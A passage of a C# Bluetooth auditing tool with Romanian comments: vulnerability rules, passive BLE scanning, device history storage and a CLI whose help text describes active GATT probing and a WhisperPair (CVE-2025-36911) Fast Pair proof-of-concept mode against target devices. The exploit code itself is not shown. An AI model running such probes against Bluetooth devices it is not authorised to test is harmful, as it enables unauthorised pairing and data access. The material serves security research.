    "evidenceRequiredForActive": "Test activ LL/SMP malformat cu nRF52840 dongle (SweynTooth test suite) pe dispozitive BLE 4.0 - 5.0.",
    "remediation": "Actualizare firmware BLE controller la revizia post-SweynTooth a producatorului SoC."
  },
  {
    "id": "WEAK-PAIRING-OR-OPEN-GATT",
    "cve": "CWE-287 / CWE-306",
    "name": "Unauthenticated GATT Exposure or Weak Pairing Protection",
    "category": "Configuration / Posture",
    "defaultConfidence": "Probabil",
    "elevatedConfidence": "Probabil",
    "signals": {
      "checkOpenGattWithoutPairing": true,
      "checkWeakProtectionLevel": true
    },
    "evidenceRequiredForActive": "Enumerare caracteristici GATT cu proprietati Read/Write fara criptare sau downgrade Just Works.",
    "remediation": "Impunere LE Secure Connections (MITM protection) si autentificare la nivel de caracteristica GATT."
  }
]
```

"\alpha01\Data\DeviceHistoryStore.cs"
```csharp
using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Text.Json;
using System.Threading.Tasks;
using BluetoothAuditor.Utils;

namespace BluetoothAuditor;

public class DeviceHistoryStore
{
    private readonly string _dbFilePath;
    private readonly PassiveLookupStore _lookupStore;
    private Dictionary<string, BluetoothDeviceRecord> _records = NewRecordMap();

    public DeviceHistoryStore(string dbFilePath, PassiveLookupStore lookupStore)
    {
        _dbFilePath = dbFilePath ?? throw new ArgumentNullException(nameof(dbFilePath));
        _lookupStore = lookupStore ?? throw new ArgumentNullException(nameof(lookupStore));
    }

    public IReadOnlyCollection<BluetoothDeviceRecord> AllRecords => _records.Values;

    private static Dictionary<string, BluetoothDeviceRecord> NewRecordMap() =>
        new(StringComparer.OrdinalIgnoreCase);

    public async Task LoadAsync()
    {
        _records = NewRecordMap();

        if (!File.Exists(_dbFilePath))
            return;

        try
        {
            string json = await File.ReadAllTextAsync(_dbFilePath);
            var loaded = JsonSerializer.Deserialize<Dictionary<string, BluetoothDeviceRecord>>(json);

            // Deserializarea creeaza un dictionar case-sensitive; reconstruim cu OrdinalIgnoreCase.
            if (loaded != null)
            {
                foreach (var kv in loaded)
                {
                    if (kv.Value != null)
                    {
                        // Compatibilitate cu istoricul salvat inainte de introducerea BluetoothTransport.
                        if (kv.Value.Security?.Transport == BluetoothTransport.Unknown &&
                            kv.Value.Advertisement != null)
                        {
                            kv.Value.Security.Transport = BluetoothTransport.BleAdvertising;
                        }
                        _records[kv.Key] = kv.Value;
                    }
                }
            }

            // Migrare: curăță numele vechi cu prefix "LE-" din istoric.
            foreach (var record in _records.Values)
            {
                if (!string.IsNullOrWhiteSpace(record.Name))
                    record.Name = NameHelper.CleanDeviceName(record.Name);
            }

            Console.WriteLine($"[DB] Istoric incarcat: {_records.Count} dispozitive.");
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[DB] Eroare la citirea {_dbFilePath}: {ex.Message}");
            _records = NewRecordMap();
        }
    }

    public (int Persisted, int Transient) ApplyPassiveObservations(IEnumerable<AdvertisementObservation> observations, bool debug)
    {
        int persisted = 0;
        int transient = 0;

        foreach (var obs in observations.OrderByDescending(o => o.Rssi))
        {
            string mac = obs.MacAddress;
            List<int> companyIds;
            List<string> companies;
            List<string> uuids;
            string? name;
            string addressKind;
            bool isStable;
            bool isConnectable;
            short rssi;
            DateTime lastSeen;

            lock (obs)
            {
                name = obs.LocalName;
                addressKind = obs.AddressKind;
                isStable = obs.IsStableAddress;
                isConnectable = obs.IsConnectable;
                rssi = obs.Rssi;
                lastSeen = obs.LastSeen;
                companyIds = obs.CompanyIds.OrderBy(id => id).ToList();
                companies = companyIds.Select(id => _lookupStore.ResolveCompanyName(id)).ToList();
                uuids = obs.ServiceUuids.OrderBy(u => u).ToList();
            }

            bool exists = _records.TryGetValue(mac, out var record);
            if (!exists && !isStable)
            {
                transient++;
                if (debug)
                {
                    Console.WriteLine($"[PASIV-SKIP] {(string.IsNullOrWhiteSpace(name) ? "(fara nume)" : name)} ({mac}) | {rssi} dBm | {addressKind}");
                }
                continue;
            }

            // Uniune cu snapshot-ul anterior: un dispozitiv care nu trimite scan response
            // in sesiunea curenta nu isi pierde UUID-urile/companiile vazute inainte.
            var previous = exists ? record!.Advertisement : null;
            var snapshot = new PassiveAdvertisementSnapshot
            {
                LastAdvertised = lastSeen,
                LastRssi = rssi,
                AddressKind = addressKind,
                Connectable = isConnectable || (previous?.Connectable ?? false),
                CompanyIds = MergeInts(previous?.CompanyIds, companyIds),
                Companies = MergeStrings(previous?.Companies, companies),
                ServiceUuids = MergeStrings(previous?.ServiceUuids, uuids)
            };

            bool isRandom = addressKind.StartsWith("Random", StringComparison.OrdinalIgnoreCase);
            if (!exists)
            {
                record = new BluetoothDeviceRecord
                {
                    MacAddress = mac,
                    Name = NameHelper.CleanDeviceName(name),
                    Vendor = _lookupStore.ResolveMacVendor(obs.Address, isRandom, companies),
                    FirstSeen = DateTime.UtcNow,
                    LastScanMode = "Passive",
                    Security = new PassiveSecurityInfo { Transport = BluetoothTransport.BleAdvertising }
                };
                _records[mac] = record;
            }

            // Curățare centralizată a prefixului "LE-" la ingestie.
            // Dacă observația curentă nu are nume, păstrăm numele deja cunoscut.
            record!.Name = NameHelper.CleanDeviceName(name ?? record.Name);

            record.Advertisement = snapshot;
            record.Security.AuditNotes = BuildPassiveNotes(record);
            persisted++;

            if (debug)
            {
                string display = string.IsNullOrWhiteSpace(record.Name) ? "(fara nume)" : record.Name;
                Console.WriteLine($"[PASIV] {display} ({mac}) | {rssi} dBm | {addressKind}");
            }
        }

        return (persisted, transient);
    }

    public async Task SaveAsync()
    {
        try
        {
            var json = JsonSerializer.Serialize(_records, new JsonSerializerOptions { WriteIndented = true });
            string tempPath = _dbFilePath + ".tmp";
            await File.WriteAllTextAsync(tempPath, json);
            File.Move(tempPath, _dbFilePath, overwrite: true);
            Console.WriteLine($"[DB] Salvat in {_dbFilePath}");
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[DB] Eroare la salvare: {ex.Message}");
        }
    }

    private static List<string> MergeStrings(IEnumerable<string>? previous, IEnumerable<string> current) =>
        (previous ?? Enumerable.Empty<string>())
            .Concat(current)
            .Where(s => !string.IsNullOrWhiteSpace(s))
            .Distinct(StringComparer.OrdinalIgnoreCase)
            .OrderBy(s => s, StringComparer.OrdinalIgnoreCase)
            .ToList();

    private static List<int> MergeInts(IEnumerable<int>? previous, IEnumerable<int> current) =>
        (previous ?? Enumerable.Empty<int>())
            .Concat(current)
            .Distinct()
            .OrderBy(i => i)
            .ToList();

    private static List<string> BuildPassiveNotes(BluetoothDeviceRecord record)
    {
        var notes = new List<string>();

        bool airoha =
            (record.Chipset?.LmpManufacturerName?.Contains("Airoha", StringComparison.OrdinalIgnoreCase) ?? false) ||
            (record.Advertisement?.CompanyIds?.Contains(148) ?? false) ||
            (record.Advertisement?.Companies?.Any(c => c.Contains("Airoha", StringComparison.OrdinalIgnoreCase)) ?? false);
        if (airoha)
            notes.Add("Chipset Airoha observat pasiv - candidat pentru verificare RACE.");

        bool fastPair =
            (record.Advertisement?.ServiceUuids?.Any(u => u.StartsWith("0000fe2c", StringComparison.OrdinalIgnoreCase) ||
                                                         u.StartsWith("FastPair_ModelID:", StringComparison.OrdinalIgnoreCase)) ?? false) ||
            (record.Security?.ExposedServices?.Any(u => u.StartsWith("0000fe2c", StringComparison.OrdinalIgnoreCase) ||
                                                       u.StartsWith("df21fe2c", StringComparison.OrdinalIgnoreCase)) ?? false);
        if (fastPair)
            notes.Add("Serviciu Google Fast Pair (0xFE2C) observat pasiv - candidat pentru verificare WhisperPair.");

        return notes;
    }
}
```

"\alpha01\Data\PassiveLookupStore.cs"
```csharp
using System;
using System.Collections.Generic;
using System.Globalization;
using System.IO;
using System.Linq;

namespace BluetoothAuditor;

public class PassiveLookupStore
{
    private readonly Dictionary<string, string> _ouiByPrefix = new(StringComparer.OrdinalIgnoreCase);
    private readonly Dictionary<int, string> _sigCompanies = new();

    public void LoadOuiDatabase(string filePath)
    {
        if (!File.Exists(filePath))
        {
            Console.WriteLine($"[LOOKUP] Fisierul OUI lipsa: {filePath}");
            return;
        }

        // Bucla secventiala: la duplicate castiga prima aparitie (deterministic).
        foreach (var line in File.ReadLines(filePath))
        {
            var item = ParseOuiLine(line);
            if (item.HasValue)
                _ouiByPrefix.TryAdd(item.Value.Oui, item.Value.Vendor);
        }

        Console.WriteLine($"[LOOKUP] OUI incarcat: {_ouiByPrefix.Count} prefixe.");
    }

    public void LoadBluetoothSigCompanies(string filePath)
    {
        if (!File.Exists(filePath))
        {
            Console.WriteLine($"[LOOKUP] Fisierul SIG lipsa: {filePath}");
            return;
        }

        int? pendingId = null;
        foreach (var rawLine in File.ReadLines(filePath))
        {
            string line = rawLine.Trim();
            if (string.IsNullOrWhiteSpace(line) || line.StartsWith("#"))
                continue;

            if (line.StartsWith("- value:") || line.StartsWith("value:"))
            {
                int colon = line.IndexOf(':');
                if (colon >= 0 && TryParseId(line[(colon + 1)..].Trim(), out int id))
                    pendingId = id;
                continue;
            }

            if (line.StartsWith("name:") && pendingId.HasValue)
            {
                string name = line[5..].Trim().Trim('\'', '"');
                _sigCompanies.TryAdd(pendingId.Value, name);
                pendingId = null;
            }
        }

        Console.WriteLine($"[LOOKUP] Bluetooth SIG incarcat: {_sigCompanies.Count} companii.");
    }

    public string ResolveMacVendor(ulong bluetoothAddress, bool isRandomAddress, IEnumerable<string>? companyNames = null)
    {
        if (isRandomAddress)
        {
            string baseText = "N/A (adresa random - OUI nu se aplica)";
            var companies = companyNames?.Where(c => !string.IsNullOrWhiteSpace(c)).ToList();
            return companies is { Count: > 0 }
                ? $"{baseText} | SIG: {string.Join(", ", companies)}"
                : baseText;
        }

        string oui = bluetoothAddress.ToString("X12")[..6];
        return _ouiByPrefix.TryGetValue(oui, out string? vendor) ? vendor : "Producator Necunoscut";
    }

    public string ResolveCompanyName(int companyId)
    {
        return _sigCompanies.TryGetValue(companyId, out string? name)
            ? name
            : $"Company ID {companyId} (0x{companyId:X4})";
    }

    /// <summary>
    /// Format Wireshark manuf: "OUI&lt;tab&gt;NumeScurt&lt;tab&gt;NumeLung". Pastram numele lung daca exista.
    /// </summary>
    private static (string Oui, string Vendor)? ParseOuiLine(string line)
    {
        if (string.IsNullOrWhiteSpace(line) || line.StartsWith("#"))
            return null;

        string prefix;
        string vendor;

        var parts = line.Split('\t', 3, StringSplitOptions.TrimEntries | StringSplitOptions.RemoveEmptyEntries);
        if (parts.Length >= 2)
        {
            prefix = parts[0];
            vendor = parts.Length >= 3 ? parts[2] : parts[1];
        }
        else
        {
            int sep = line.IndexOf(' ');
            if (sep <= 0) return null;
            prefix = line[..sep];
            vendor = line[(sep + 1)..].Trim();
        }

        int slash = prefix.IndexOf('/');
        if (slash >= 0) prefix = prefix[..slash];

        string oui = prefix.Replace(":", "").Replace("-", "").Trim().ToUpperInvariant();
        if (oui.Length != 6 || string.IsNullOrWhiteSpace(vendor)) return null;

        return (oui, vendor);
    }

    private static bool TryParseId(string raw, out int id)
    {
        if (raw.StartsWith("0x", StringComparison.OrdinalIgnoreCase))
            return int.TryParse(raw[2..], NumberStyles.HexNumber, CultureInfo.InvariantCulture, out id);

        return int.TryParse(raw, out id);
    }
}
```

"\alpha01\Models\BluetoothDeviceRecord.cs"
```csharp
using System;
using System.Collections.Generic;
using System.Text.Json.Serialization;

namespace BluetoothAuditor;

/// <summary>
/// Tipul de transport Bluetooth. Distincție critică pentru Dual-Mode devices
/// (același dispozitiv fizic poate avea adrese diferite pe Classic și BLE).
/// </summary>
public enum BluetoothTransport
{
    Unknown,
    BleAdvertising,     // Văzut doar pasiv prin advertising, neconectat
    BleConnected,       // BLE conectat/împerecheat cu gazda
    BrEdrClassic        // Bluetooth Classic (BR/EDR) conectat/împerecheat
}

public class AdvertisementObservation
{
    public ulong Address { get; set; }
    public string MacAddress => Address.ToString("X12");
    public string? LocalName { get; set; }
    public short Rssi { get; set; }
    public DateTime LastSeen { get; set; }
    public int PacketCount { get; set; }
    public bool IsConnectable { get; set; }
    public string AddressKind { get; set; } = "Unspecified";
    public bool IsStableAddress { get; set; }
    public HashSet<int> CompanyIds { get; } = new();
    public HashSet<string> ServiceUuids { get; } = new(StringComparer.OrdinalIgnoreCase);
}

public class PassiveAdvertisementSnapshot
{
    public DateTime LastAdvertised { get; set; }
    public int? LastRssi { get; set; }
    public string? AddressKind { get; set; }
    public bool Connectable { get; set; }
    /// <summary>Nume rezolvate din Bluetooth SIG (pentru afișare / cuvinte cheie).</summary>
    public List<string> Companies { get; set; } = new();
    public List<int> CompanyIds { get; set; } = new();
    public List<string> ServiceUuids { get; set; } = new();
}

public class PassiveChipsetInfo
{
    public int? LmpManufacturerId { get; set; }
    public string LmpManufacturerName { get; set; } = "Necunoscut";
    public string LmpVersion { get; set; } = "Necunoscuta";
    public string? LmpSubversion { get; set; }
    public int? DeviceIdSource { get; set; }
    public int? DeviceIdVendorId { get; set; }
    public string? DeviceIdVendorName { get; set; }
    public int? DeviceIdProductId { get; set; }
}

public class PassiveHardwareInfo
{
    public List<string> HardwareIds { get; set; } = new();
    public string? FirmwareRevision { get; set; }
    public string? HardwareRevision { get; set; }
    public string? GattManufacturerName { get; set; }
}

/// <summary>
/// Dovadă colectată printr-o citire GATT controlată, fără pairing/bonding,
/// pe un serviciu specificat de o regulă din vulnerabilities.json.
/// </summary>
public sealed class GattReadEvidence
{
    public string ServiceUuid { get; set; } = string.Empty;
    public string CharacteristicUuid { get; set; } = string.Empty;
    public string RuleId { get; set; } = string.Empty;
    public string Status { get; set; } = string.Empty;
    public bool Protected { get; set; }
    public string? Value { get; set; }
    public string? ValueHex { get; set; }
}

public class PassiveSecurityInfo
{
    /// <summary>
    /// Transportul Bluetooth detectat. Înlocuiește șirul liber "BLE (doar advertising)"
    /// cu o etichetă tipizată pentru a preveni confuziile între Classic și BLE.
    /// </summary>
    public BluetoothTransport Transport { get; set; } = BluetoothTransport.Unknown;

    /// <summary>
    /// Numele human-readable al transportului (folosit la afișare / JSON export).
    /// </summary>
    public string ConnectionType
    {
        get => Transport switch
        {
            BluetoothTransport.BleAdvertising => "BLE (advertising pasiv)",
            BluetoothTransport.BleConnected => "BLE (conectat/împerecheat)",
            BluetoothTransport.BrEdrClassic => "BR/EDR (Classic)",
            _ => "Necunoscut"
        };
        set { /* setter gol pentru compatibilitate JSON la deserializare */ }
    }

    public bool IsPaired { get; set; }
    public string? ProtectionLevel { get; set; }
    public string? GattAccess { get; set; }
    public List<string> ExposedServices { get; set; } = new();
    public List<string> AuditNotes { get; set; } = new();

    /// <summary>
    /// Rezultatele citirilor neautentificate pe serviciile din reguli
    /// (valoare text/hex pentru succes, status pentru protecție/refuz).
    /// </summary>
    public List<GattReadEvidence> UnauthenticatedReads { get; set; } = new();

    /// <summary>
    /// Flag setat de ActiveGattProber când sonda WhisperPair reușește:
    /// citire neautentificată pe serviciul Fast Pair (0xFE2C) pe un dispozitiv neîmperecheat.
    /// ReconEngine folosește acest flag pentru a ridica încrederea la Probabil în triajul
    /// de după sondarea activă, fără a se baza pe Model ID (care s-a dovedit instabil).
    /// </summary>
    public bool FastPairUnauthenticatedReadConfirmed { get; set; }

    /// <summary>
    /// Flag setat de KeyBasedPairingProber când Providerul răspunde la o cerere
    /// Key-based Pairing (0xFE2C1234) fără pairing mode. Confirmare activă
    /// WhisperPair (CVE-2025-36911), mai puternică decât citirea neautentificată.
    /// </summary>
    public bool WhisperPairActiveConfirmed { get; set; }
}

public class BluetoothDeviceRecord
{
    public string MacAddress { get; set; } = string.Empty;
    public string Name { get; set; } = string.Empty;
    public string Vendor { get; set; } = string.Empty;
    public PassiveChipsetInfo Chipset { get; set; } = new();
    public PassiveHardwareInfo Hardware { get; set; } = new();
    public PassiveSecurityInfo Security { get; set; } = new();
    public PassiveAdvertisementSnapshot? Advertisement { get; set; }
    public string LastScanMode { get; set; } = "Passive";
    public DateTime FirstSeen { get; set; }
    public DateTime LastConnected { get; set; }
    public int ConnectionCount { get; set; }

    [JsonIgnore]
    public int? LastRssi => Advertisement?.LastRssi;

    [JsonIgnore]
    public bool? IsConnectable => Advertisement?.Connectable;
}
```

"\alpha01\Models\ConnectedDeviceChecker.cs"
```csharp
using System;
using System.Collections.Generic;
using System.Linq;
using System.Text.RegularExpressions;
using System.Threading.Tasks;
using Windows.Devices.Bluetooth;
using Windows.Devices.Enumeration;
using BluetoothAuditor.Utils;

namespace BluetoothAuditor;

public record ConnectedDeviceInfo(string Name, string Id, string Transport);

public static class ConnectedDeviceChecker
{
    // Regex pentru extragerea MAC-ului din DeviceInformation.Id
    private static readonly Regex MacRegex = new(
        @"([0-9A-Fa-f]{2}[:-]){5}[0-9A-Fa-f]{2}",
        RegexOptions.Compiled);

    private static readonly string[] RequestedProps = new[]
    {
        "System.Devices.Aep.ProtocolId",
        "System.Devices.Aep.IsConnected"
    };

    public static async Task<List<ConnectedDeviceInfo>> CheckAndPrintConnectedAsync()
    {
        var connected = new List<ConnectedDeviceInfo>();

        try
        {
            // ============================================================
            // 1. BLUETOOTH CLASSIC (BR/EDR) - dispozitive împerecheate
            // ============================================================
            var classicSelector = BluetoothDevice.GetDeviceSelectorFromPairingState(true);
            var classicDevices = await DeviceInformation.FindAllAsync(classicSelector, RequestedProps);

            foreach (var dev in classicDevices)
            {
                if (!IsConnected(dev)) continue;
                connected.Add(new ConnectedDeviceInfo(
                    NameHelper.CleanDeviceName(dev.Name),
                    dev.Id,
                    "Classic"));
            }

            // ============================================================
            // 2. BLUETOOTH LOW ENERGY (BLE) - dispozitive împerecheate
            // ============================================================
            var bleSelector = BluetoothLEDevice.GetDeviceSelectorFromPairingState(true);
            var bleDevices = await DeviceInformation.FindAllAsync(bleSelector, RequestedProps);

            foreach (var dev in bleDevices)
            {
                if (!IsConnected(dev)) continue;

                // Evităm duplicatele: unele dispozitive Dual-Mode apar în ambele liste
                // cu același DeviceId. Verificăm dacă nu cumva deja există.
                if (connected.Any(c => c.Id == dev.Id)) continue;

                connected.Add(new ConnectedDeviceInfo(
                    NameHelper.CleanDeviceName(dev.Name),
                    dev.Id,
                    "BLE"));
            }
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[CONECTAT] Nu am putut enumera dispozitivele conectate: {ex.Message}");
            return connected;
        }

        if (connected.Count == 0)
        {
            Console.WriteLine("[CONECTAT] Nu exista niciun dispozitiv Bluetooth conectat la laptop in acest moment.");
        }
        else
        {
            Console.WriteLine($"[CONECTAT] Da, exista {connected.Count} dispozitiv(e) conectat(e) la laptop:");
            foreach (var item in connected)
            {
                // Afișăm explicit transportul pentru claritate
                string transportTag = item.Transport == "Classic" ? "BR/EDR" : "BLE";
                Console.WriteLine($" - [{transportTag}] {item.Name} ({item.Id})");
            }
        }

        return connected;
    }

    /// <summary>
    /// Verifică dacă dispozitivul este în stare conectată folosind proprietatea AEP.
    /// </summary>
    private static bool IsConnected(DeviceInformation dev)
    {
        if (dev.Properties.TryGetValue("System.Devices.Aep.IsConnected", out var value))
        {
            if (value is bool b) return b;
            if (bool.TryParse(value.ToString(), out bool parsed)) return parsed;
        }
        return true;
    }
}
```

"\alpha01\Models\ScanOptions.cs"
```csharp
using System;
using System.Collections.Generic;

namespace BluetoothAuditor;

/// <summary>
/// Rezultatul parsării argumentelor CLI. Conține opțiunile parse și lista de erori.
/// Dacă HasErrors este true, Main afișează help-ul și returnează cod de ieșire 1.
/// </summary>
public class ParseResult
{
    public ScanOptions Options { get; init; } = new();
    public List<string> Errors { get; } = new();
    public bool HasErrors => Errors.Count > 0;
}

public class ScanOptions
{
    public int ScanSeconds { get; private set; } = 8;
    public bool ActiveScan { get; private set; }
    public bool Recon { get; private set; }
    public bool WhisperPoc { get; private set; }
    public bool OneShotWhisper { get; private set; }
    public int? FastPairModelId { get; private set; }
    public bool WhisperEncryptedOnly { get; private set; }
    public bool WhisperSelfTest { get; private set; }
    public bool ReportSelfTest { get; private set; }
    public bool Report { get; private set; }
    public string ReportPath { get; private set; } = "raport.json";
    public string? Target { get; private set; }
    public bool Debug { get; private set; }
    public bool ShowHelp { get; private set; }
    public TimeSpan DeviceTimeout { get; private set; } = TimeSpan.FromSeconds(15);
    public TimeSpan EnumTimeout { get; private set; } = TimeSpan.FromSeconds(15);
    public string BaseDirectory { get; } = AppContext.BaseDirectory;

    /// <summary>
    /// Parsează argumentele CLI și returnează un ParseResult cu opțiuni și erori.
    /// Nu apelează Environment.Exit - Main decide ce face cu erorile.
    /// </summary>
    public static ParseResult Parse(string[] args)
    {
        var result = new ParseResult();
        var o = result.Options;
        bool scanSpecified = false;

        foreach (var raw in args ?? Array.Empty<string>())
        {
            string a = raw.Trim();
            string lower = a.ToLowerInvariant();

            if (lower is "--help" or "-h" or "/?")
            {
                o.ShowHelp = true;
                return result;
            }
            else if (lower == "--no-scan")
            {
                o.ScanSeconds = 0;
                scanSpecified = true;
            }
            else if (lower == "--scan")
            {
                // --scan fără valoare: eroare explicită, nu se ignoră silențios
                result.Errors.Add("Opțiunea --scan necesită o valoare (ex: --scan=10).");
            }
            else if (lower.StartsWith("--scan="))
            {
                string value = a["--scan=".Length..];
                if (int.TryParse(value, out int s) && s > 0)
                {
                    o.ScanSeconds = s;
                    scanSpecified = true;
                }
                else
                    result.Errors.Add($"Valoare invalidă pentru --scan: '{value}'. Se așteaptă un număr întreg pozitiv.");
            }
            else if (lower == "--active-scan") o.ActiveScan = true;
            else if (lower == "--recon") o.Recon = true;
            else if (lower == "--whisper") o.OneShotWhisper = true;
            else if (lower == "--whisper-selftest") o.WhisperSelfTest = true;
            else if (lower == "--report-selftest") o.ReportSelfTest = true;
            else if (lower == "--target")
            {
                result.Errors.Add("Opțiunea --target necesită o valoare (ex: --target=2CE2AD64).");
            }
            else if (lower.StartsWith("--target="))
            {
                string value = a[(a.IndexOf('=') + 1)..].Trim();
                if (!string.IsNullOrEmpty(value))
                    o.Target = value;
                else
                    result.Errors.Add("Opțiunea --target necesită o valoare (ex: --target=2CE2AD64).");
            }
            // Alias istoric: --connect[=X] == --recon [--target=X]
            else if (lower == "--connect")
            {
                o.Recon = true;
            }
            else if (lower.StartsWith("--connect="))
            {
                o.Recon = true;
                string value = a[(a.IndexOf('=') + 1)..].Trim();
                if (!string.IsNullOrEmpty(value))
                    o.Target = value;
            }
            else if (lower == "--whisper-poc")
            {
                o.WhisperPoc = true;
            }
            else if (lower.StartsWith("--whisper-poc="))
            {
                o.WhisperPoc = true;
                string value = a[(a.IndexOf('=') + 1)..].Trim();
                if (!string.IsNullOrEmpty(value))
                    o.Target = value;
            }
            else if (lower.StartsWith("--model-id="))
            {
                string value = a[(a.IndexOf('=') + 1)..].Trim();
                bool parsed = value.StartsWith("0x", StringComparison.OrdinalIgnoreCase)
                    ? int.TryParse(value[2..], System.Globalization.NumberStyles.HexNumber,
                        System.Globalization.CultureInfo.InvariantCulture, out int mid)
                    : int.TryParse(value, out mid);

                if (parsed && mid > 0)
                    o.FastPairModelId = mid;
                else
                    result.Errors.Add($"Valoare invalidă pentru --model-id: '{value}'. " +
                                      "Se așteaptă un Model ID Fast Pair (decimal sau 0xHEX).");
            }
            else if (lower is "--whisper-encrypted-only")
            {
                o.WhisperEncryptedOnly = true;
            }
            else if (lower == "--debug") o.Debug = true;
            else if (lower == "--report") o.Report = true;
            else if (lower.StartsWith("--report="))
            {
                o.Report = true;
                string value = a[(a.IndexOf('=') + 1)..].Trim();
                if (!string.IsNullOrEmpty(value))
                    o.ReportPath = value;
            }
            else if (lower.StartsWith("--timeout="))
            {
                string value = a["--timeout=".Length..];
                if (int.TryParse(value, out int t) && t > 0)
                    o.DeviceTimeout = TimeSpan.FromSeconds(t);
                else
                    result.Errors.Add($"Valoare invalidă pentru --timeout: '{value}'.");
            }
            else if (lower.StartsWith("--enum-timeout="))
            {
                string value = a["--enum-timeout=".Length..];
                if (int.TryParse(value, out int et) && et > 0)
                    o.EnumTimeout = TimeSpan.FromSeconds(et);
                else
                    result.Errors.Add($"Valoare invalidă pentru --enum-timeout: '{value}'.");
            }
            else if (lower.StartsWith("--"))
            {
                result.Errors.Add($"Opțiune necunoscută: '{a}'. Folosește --help pentru instrucțiuni.");
            }
        }

        if (o.OneShotWhisper)
        {
            // O singură comandă: scanare -> triaj -> PoC criptat -> raport.
            if (!scanSpecified)
                o.ScanSeconds = 30;

            o.Recon = true;
            o.WhisperPoc = true;
            o.WhisperEncryptedOnly = true;
            o.Report = true;
        }

        return result;
    }

    /// <summary>Aplică ținta și Model ID-ul rezolvate dintr-un fișier de configurare, dacă nu au fost date explicit.</summary>
    internal void ApplyResolvedTarget(string mac, int? modelId)
    {
        if (string.IsNullOrWhiteSpace(Target))
            Target = mac;

        if (FastPairModelId is null && modelId is not null)
            FastPairModelId = modelId;
    }

    /// <summary>True daca nu exista tinta sau daca MAC-ul / numele se potrivesc cu tinta.</summary>
    public bool MatchesFilter(string? macAddress, string? name)
    {
        string? filter = Target;
        if (string.IsNullOrWhiteSpace(filter))
            return true;

        string normalizedFilter = NormalizeMac(filter);
        string normalizedMac = NormalizeMac(macAddress ?? string.Empty);

        if (normalizedFilter.Length >= 4 &&
            normalizedMac.Length == 12 &&
            normalizedMac.Contains(normalizedFilter, StringComparison.OrdinalIgnoreCase))
        {
            return true;
        }

        return !string.IsNullOrWhiteSpace(name) &&
               name.Contains(filter, StringComparison.OrdinalIgnoreCase);
    }

    public static string NormalizeMac(string value)
    {
        char[] hex = new char[value.Length];
        int idx = 0;
        foreach (char c in value)
        {
            if (Uri.IsHexDigit(c))
                hex[idx++] = char.ToUpperInvariant(c);
        }
        return idx >= 4 ? new string(hex, 0, idx) : string.Empty;
    }

    public int DeviceTimeoutSeconds => (int)Math.Max(1, DeviceTimeout.TotalSeconds);
    public int EnumTimeoutSeconds => (int)Math.Max(1, EnumTimeout.TotalSeconds);

    public static void PrintHelp()
    {
        Console.WriteLine("""
        Utilizare:
          dotnet run -- [optiuni]

        Moduri (se pot combina):
          (implicit)               Scanare pasiva BLE; fara triaj.
          --recon                  Ruleaza triajul pasiv (ReconEngine) si salveaza candidatii.
          --active-scan            Sondeaza GATT tintele (servicii, 0x180A, test 0xFE2C).
          --whisper                O comanda: scanare + triaj + PoC criptat + raport.
                                   Ia tinta si Model ID din whisper_targets.json
                                   (sau dintr-un candidat unic gasit la scanare).
          --whisper-poc            PoC WhisperPair (CVE-2025-36911): Key-based Pairing + raspuns.

        Tinta:
          --target=<MAC|nume>      Filtreaza o singura tinta (fragment MAC sau nume).

        Scanare:
          --scan=<secunde>         Durata scanarii pasive BLE (implicit: 8).
          --no-scan                Sare peste scanare; foloseste istoricul devices_db.json.

        WhisperPair:
          --model-id=<id>          Model ID Fast Pair (decimal sau 0xHEX) pentru cheia Anti-Spoofing.
          --whisper-encrypted-only Doar cererea conforma (ECDH+AES), fara variantele RAW.

        Raport:
          --report[=<fisier>]      Genereaza raportul JSON final (implicit: raport.json).

        Diagnostic:
          --whisper-selftest       Teste deterministe crypto/parser (fara hardware).
          --report-selftest        Teste deterministe raport JSON (fara hardware).
          --debug                  Afiseaza detalii suplimentare la scanare/filtrare.
          --timeout=<sec>          Timeout conectare pentru sondele active (implicit: 15).
          --enum-timeout=<sec>     Timeout enumerare servicii GATT (implicit: 15).
          --help, -h               Afiseaza acest mesaj si iese.

        Alias-uri pastrate pentru compatibilitate:
          --connect[=<tinta>]      Echivalent cu --recon [--target=<tinta>].
          --whisper-poc=<tinta>    Echivalent cu --target=<tinta> --whisper-poc.

        Exemple:
          dotnet run -- --whisper
          dotnet run -- --help
          dotnet run -- --scan=10 --debug
          dotnet run -- --no-scan --target=2CE2AD64 --recon
          dotnet run -- --scan=30 --target=2CE2AD64 --recon --active-scan --report
          dotnet run -- --no-scan --target=2CE2AD64 --active-scan
          dotnet run -- --scan=30 --target=2CE2AD64 --whisper-poc --model-id=11125027 --whisper-encrypted-only
          dotnet run -- --whisper-selftest
        """);
    }
}
```
```

"\alpha01\PassiveDetection\PassiveDetectionService.cs"
```csharp
using System;
using System.Collections.Concurrent;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Linq;
using System.Runtime.InteropServices.WindowsRuntime;
using System.Threading.Tasks;
using Windows.Devices.Bluetooth;
using Windows.Devices.Bluetooth.Advertisement;
using Windows.Devices.Radios;

namespace BluetoothAuditor;

public class PassiveDetectionService
{
    private readonly PassiveLookupStore _lookupStore;
    private readonly DeviceHistoryStore _historyStore;

    public PassiveDetectionService(PassiveLookupStore lookupStore, DeviceHistoryStore historyStore)
    {
        _lookupStore = lookupStore ?? throw new ArgumentNullException(nameof(lookupStore));
        _historyStore = historyStore ?? throw new ArgumentNullException(nameof(historyStore));
    }

    public async Task<List<BluetoothDeviceRecord>> ExecuteAsync(ScanOptions options)
    {
        if (options == null) throw new ArgumentNullException(nameof(options));

        var sw = Stopwatch.StartNew();
        string baseDir = options.BaseDirectory;

        await Task.WhenAll(
            Task.Run(() => _lookupStore.LoadOuiDatabase(Path.Combine(baseDir, "master_oui.txt"))),
            Task.Run(() => _lookupStore.LoadBluetoothSigCompanies(Path.Combine(baseDir, "company_identifiers.yaml"))),
            _historyStore.LoadAsync()
        );

        var sessionStart = DateTime.UtcNow;
        var observations = await CaptureAdvertisementsAsync(options);
        var (persisted, transient) = _historyStore.ApplyPassiveObservations(observations, options.Debug);
        await _historyStore.SaveAsync();

        sw.Stop();
        Console.WriteLine($"[PASIV] Finalizat in {sw.ElapsedMilliseconds} ms | observate: {observations.Count}, persistate: {persisted}, rotative ignorate: {transient}.");

        bool sessionOnly = options.ScanSeconds > 0;
        return _historyStore.AllRecords
            .Where(r => r.Advertisement != null &&
                        (!sessionOnly || r.Advertisement.LastAdvertised.ToUniversalTime() >= sessionStart))
